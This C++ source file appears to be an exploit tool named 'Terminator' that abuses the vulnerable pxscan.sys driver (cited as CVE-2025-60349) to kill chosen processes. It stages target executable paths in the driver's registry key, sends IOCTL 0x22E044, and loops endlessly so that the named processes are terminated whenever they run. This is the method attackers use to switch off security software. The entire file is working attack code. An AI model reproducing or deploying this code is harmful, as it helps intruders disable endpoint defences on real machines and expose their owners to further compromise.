#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>
#include <wchar.h>
// reg.h ships with the Windows SDK; on MinGW the registry APIs
// (RegCreateKeyExW/RegSetValueExW/RegDeleteTreeW) come from <Windows.h>.

namespace {
    // pxscan.sys (Prevx, CVE-2025-60349).
    // Verified against the public PoC:
    // https://github.com/wwwab123/pxscan_ZwDeleteFile_ZwTerminateProcess_BSOD_BYOVD (pxctl.cpp)
    //   * device \\.\pxscan (admin-only SDDL)
    //   * HKLM\SYSTEM\CurrentControlSet\Services\pxscan\Files:
    //     "c_rem" = REG_SZ "<count>", "0".."N-1" = REG_SZ "<abs image path>"
    //   * IOCTL 0x22E044 (NULL input) spawns worker threads
    //   * process kill only matches in round 1, ~10 s after the IOCTL
    //     (full path must contain a drive colon, Win32 namespace)
    constexpr DWORD IOCTL_SCAN = 0x22E044;
    constexpr const wchar_t* DRIVER_PATH = L"\\\\.\\pxscan";
    constexpr const wchar_t* REG_FILES_PATH = L"SYSTEM\\CurrentControlSet\\Services\\pxscan\\Files";
    constexpr DWORD KILL_ROUND_DELAY_MS = 10000;  // first kill round fires ~10 s after the IOCTL

    // Stage target image paths under ...\Services\pxscan\Files.
    BOOL PublishTargets(const std::vector<std::wstring>& paths) {
        HKEY hKey = NULL;
        LONG status = RegCreateKeyExW(HKEY_LOCAL_MACHINE, REG_FILES_PATH, 0, nullptr,
                                      REG_OPTION_NON_VOLATILE, KEY_SET_VALUE,
                                      nullptr, &hKey, nullptr);
        if (status != ERROR_SUCCESS) {
            printf("[-] RegCreateKeyExW(Files) failed. Error: %lu\n", (DWORD)status);
            return FALSE;
        }

        const std::wstring countStr = std::to_wstring(paths.size());
        status = RegSetValueExW(hKey, L"c_rem", 0, REG_SZ,
                                (const BYTE*)countStr.c_str(),
                                (DWORD)((countStr.size() + 1) * sizeof(wchar_t)));
        if (status != ERROR_SUCCESS) {
            printf("[-] RegSetValueExW(c_rem) failed. Error: %lu\n", (DWORD)status);
            RegCloseKey(hKey);
            return FALSE;
        }

        for (size_t i = 0; i < paths.size(); ++i) {
            const std::wstring indexStr = std::to_wstring(i);
            status = RegSetValueExW(hKey, indexStr.c_str(), 0, REG_SZ,
                                    (const BYTE*)paths[i].c_str(),
                                    (DWORD)((paths[i].size() + 1) * sizeof(wchar_t)));
            if (status != ERROR_SUCCESS) {
                printf("[-] RegSetValueExW(Files\\%s) failed. Error: %lu\n",
                       indexStr.c_str(), (DWORD)status);
                RegCloseKey(hKey);
                return FALSE;
            }
            printf("[*] Files\\%s = \"%ls\", c_rem = %ls\n",
                   indexStr.c_str(), paths[i].c_str(), countStr.c_str());
        }

        RegCloseKey(hKey);
        return TRUE;
    }

    // Remove the staged targets so later worker rounds do not re-match them.
    void ClearTargets() {
        LONG status = RegDeleteTreeW(HKEY_LOCAL_MACHINE, REG_FILES_PATH);
        if (status == ERROR_SUCCESS || status == ERROR_FILE_NOT_FOUND || status == ERROR_PATH_NOT_FOUND) {
            printf("[+] Files registry key cleared.\n");
        } else {
            printf("[-] RegDeleteTreeW(Files) failed. Error: %lu\n", (DWORD)status);
        }
    }

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;


    HANDLE hDevice = CreateFileW(DRIVER_PATH, GENERIC_READ | GENERIC_WRITE,
                                 FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                 OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Connected to driver. Monitoring for processes...\n");

    DWORD bytesReturned;

    while (true) {
        bytesReturned = 0;
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        if (pids.empty()) {
            Sleep(300);
            continue;
        }

        // The driver takes targets from the registry, not the IOCTL buffer:
        // resolve the full Win32 image path of every target PID.
        std::vector<std::wstring> images;
        for (DWORD pid : pids) {
            HANDLE hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
            if (hProc == NULL) {
                printf("[-] OpenProcess failed for PID %lu. Error: %lu\n", pid, GetLastError());
                continue;
            }
            WCHAR imagePath[MAX_PATH] = { 0 };
            DWORD imageSize = MAX_PATH;
            if (QueryFullProcessImageNameW(hProc, 0, imagePath, &imageSize)) {
                if (std::find(images.begin(), images.end(), imagePath) == images.end()) {
                    images.push_back(imagePath);
                }
            } else {
                printf("[-] QueryFullProcessImageNameW failed for PID %lu. Error: %lu\n", pid, GetLastError());
            }
            CloseHandle(hProc);
        }
        if (images.empty()) {
            Sleep(300);
            continue;
        }

        if (!PublishTargets(images)) {
            Sleep(300);
            continue;
        }

        printf("[*] Sending IOCTL 0x22E044 (%zu target(s)); first kill round fires in ~10 s...\n", images.size());

        // NULL input / NULL output: targets come from the registry.
        BOOL success = DeviceIoControl(hDevice, IOCTL_SCAN,
                                       nullptr, 0,
                                       nullptr, 0,
                                       &bytesReturned, nullptr);
        if (!success) {
            printf("[-] DeviceIoControl failed. Error: %lu\n", GetLastError());
            ClearTargets();
            Sleep(300);
            continue;
        }
        printf("[+] Success! IOCTL sent, waiting for kill round 1...\n");

        // Kill matches only in round 1 (~10 s after the IOCTL); give it time,
        // then drop the registry key so rounds 2-5 have nothing to match.
        Sleep(KILL_ROUND_DELAY_MS);
        ClearTargets();
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
